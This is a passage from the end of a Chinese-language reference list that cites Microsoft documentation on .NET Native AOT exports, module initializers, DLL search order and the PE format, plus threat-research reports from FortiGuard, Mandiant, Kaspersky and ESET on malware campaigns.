- [28] [Microsoft Learn – 使用 Native AOT 实现本机导出](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – 动态链接库搜索顺序](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – PE 格式](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – 揭示嵌入合法软件中的 SectopRAT 变种](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – 窃取 LIGHTSHOW（第一部分）](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – FlashHole 行动](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – 基于 XAML 的 .NET 加载框架 NetamLoader](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks 劫持搜狗输入法的品牌推广机制](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
